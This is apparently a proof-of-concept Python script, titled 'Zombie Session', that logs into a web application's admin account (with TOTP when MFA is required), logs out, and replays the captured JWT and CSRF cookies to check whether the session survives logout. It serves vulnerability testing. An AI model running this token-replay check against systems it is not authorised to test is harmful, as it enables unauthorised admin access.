# === IMPORTS === #

import os
import sys
import time
import pyotp
import requests
from pwn import log
from dotenv import load_dotenv,unset_key

# === VARIABLES === #

SECRETS = load_dotenv()

# Load env variables to local variables

URL= os.getenv("IP")
ADMIN_MAIL = os.getenv("ADMIN_MAIL")
ADMIN_PASS = os.getenv("ADMIN_PASS")

# === FUNCTIONS === #

def print_banner():
  print("""
\033[32m▒███████▒ ▒█████   ███▄ ▄███▓ ▄▄▄▄    ██▓▓█████ \033[31m  ██████ ▓█████   ██████   ██████  ██▓ ▒█████   ███▄    █ \033[0m
\033[32m▒ ▒ ▒ ▄▀░▒██▒  ██▒▓██▒▀█▀ ██▒▓█████▄ ▓██▒▓█   ▀ \033[31m▒██    ▒ ▓█   ▀ ▒██    ▒ ▒██    ▒ ▓██▒▒██▒  ██▒ ██ ▀█   █ \033[0m
\033[32m░ ▒ ▄▀▒░ ▒██░  ██▒▓██    ▓██░▒██▒ ▄██▒██▒▒███   \033[31m░ ▓██▄   ▒███   ░ ▓██▄   ░ ▓██▄   ▒██▒▒██░  ██▒▓██  ▀█ ██▒\033[0m
\033[32m  ▄▀▒   ░▒██   ██░▒██    ▒██ ▒██░█▀  ░██░▒▓█  ▄ \033[31m  ▒   ██▒▒▓█  ▄   ▒   ██▒  ▒   ██▒░██░▒██   ██░▓██▒  ▐▌██▒\033[0m
\033[32m▒███████▒░ ████▓▒░▒██▒   ░██▒░▓█  ▀█▓░██░░▒████▒\033[31m▒██████▒▒░▒████▒▒██████▒▒▒██████▒▒░██░░ ████▓▒░▒██░   ▓██░\033[0m
\033[32m░▒▒ ▓░▒░▒░ ▒░▒░▒░ ░ ▒░   ░  ░░▒▓███▀▒░▓  ░░ ▒░ ░\033[31m▒ ▒▓▒ ▒ ░░░ ▒░ ░▒ ▒▓▒ ▒ ░▒ ▒▓▒ ▒ ░░▓  ░ ▒░▒░▒░ ░ ▒░   ▒ ▒ \033[0m
\033[32m░░▒ ▒ ░ ▒  ░ ▒ ▒░ ░  ░      ░▒░▒   ░  ▒ ░ ░ ░  ░\033[31m░ ░▒  ░ ░ ░ ░  ░░ ░▒  ░ ░░ ░▒  ░ ░ ▒ ░  ░ ▒ ▒░ ░ ░░   ░ ▒░\033[0m
\033[32m░ ░ ░ ░ ░░ ░ ░ ▒  ░      ░    ░    ░  ▒ ░   ░   \033[31m░  ░  ░     ░   ░  ░  ░  ░  ░  ░   ▒ ░░ ░ ░ ▒     ░   ░ ░ \033[0m
\033[32m  ░ ░        ░ ░         ░    ░       ░     ░  ░\033[31m      ░     ░  ░      ░        ░   ░      ░ ░           ░ \033[0m
\033[32m░                                  ░            \033[31m                                                          \033[0m

                                      \033[95mdesigned by foxploit\033[0m
  """)

def admin_login():
  tokens = []
  admin_progress = log.progress("Trying login on admin account")
  time.sleep(1)
  admin_session = requests.Session()
  r      = admin_session.post(f"http://{URL}:8080/api/login", json={"email": f"{ADMIN_MAIL}", "password": f"{ADMIN_PASS}"})
  if r.status_code == 200:
    csrf = admin_session.cookies.get("gtx_csrf")
    jwt  = admin_session.cookies.get("gtx_session")
    if csrf != None and jwt != None:
      tokens.append(jwt)
      tokens.append(csrf)
      admin_progress.success("\033[92mAdmin Tokens were obtained\033[0m")
    else:
      admin_progress.failure("No Tokens were obtained")
      sys.exit(1)
  else:
    if "MFA_REQUIRED" in r.text:
      TOTP_CODE = os.getenv("TOTP_CODE")
      r           = admin_session.post(f"http://{URL}:8080/api/login", json={"email": f"{ADMIN_MAIL}", "password": f"{ADMIN_PASS}", "totp_code": f"{pyotp.TOTP(TOTP_CODE).now()}"}) # type: ignore
      if r.status_code == 200:
        csrf = admin_session.cookies.get("gtx_csrf")
        jwt  = admin_session.cookies.get("gtx_session")
        if csrf != None and jwt != None:
          tokens.append(jwt)
          tokens.append(csrf)
          admin_progress.success("\033[92mAdmin Tokens were obtained\033[0m")
        else:
          admin_progress.failure("No Tokens were obtained")
          sys.exit(1)
      else:
        admin_progress.failure("Login on admin account failed")
        sys.exit(1)
    else:
      admin_progress.failure("Login on admin account failed")
      sys.exit(1)
  return admin_session, tokens

def Zombie_Session(admin_session, tokens):
  poc = log.progress("Executing PoC")
  time.sleep(1)
  log.warning("\033[36mTokens previous to logout:\033[0m")
  log.info(f"First Request JWT: \033[36m{tokens[0]}\033[0m")
  log.info(f"First Request CSRF: \033[36m{tokens[1]}\033[0m")
  token_proc = log.progress("Logging out from the web")
  time.sleep(1)
  r = admin_session.post(f"http://{URL}:8080/api/logout", headers={"X-CSRF-Token": f"{tokens[1]}"})
  if r.status_code == 200:
    token_proc.success("\033[92mAdmin was 'logged out'\033[0m")
  else:
    token_proc.failure("Admin logout failed")
    poc.failure("PoC failed")
    sys.exit(1)
  time.sleep(2)
  zombie = log.progress("Trying to access Admin data with previous tokens")
  time.sleep(1)
  replay_session = requests.Session()
  replay_session.cookies.set("gtx_session", tokens[0])
  replay_session.cookies.set("gtx_csrf", tokens[1])
  r = replay_session.get(f"http://{URL}:8080/api/me")
  if r.status_code == 200:
    zombie.success(f"Token still valid after logout! \033[92m{r.text}\033[0m")
    log.info(f"Second Request JWT: \033[92m{replay_session.cookies.get("gtx_session")}\033[0m")
    log.info(f"Second Request CSRF: \033[92m{replay_session.cookies.get("gtx_csrf")}\033[0m")
    poc.success("\033[92mPoC was executed successfully\033[0m")
  else:
    zombie.failure(f"Token invalidated correctly (status {r.status_code})")

if __name__ == "__main__":
  try:
    print_banner()
    admin_session, tokens = admin_login()
    time.sleep(1)
    Zombie_Session(admin_session, tokens)
  except (KeyError, TypeError):
    log.failure("Previous .env key are present on .env file, the programm will proceed to clean them")
    for k in ("TOTP", "TOTP_CODE"):
        unset_key("LedgerBleed/.env", k)
        os.environ.pop(k, None)
    time.sleep(1)
    SECRETS = load_dotenv()
    time.sleep(1)
    admin_session, tokens = admin_login()
    time.sleep(1)
    Zombie_Session(admin_session, tokens)
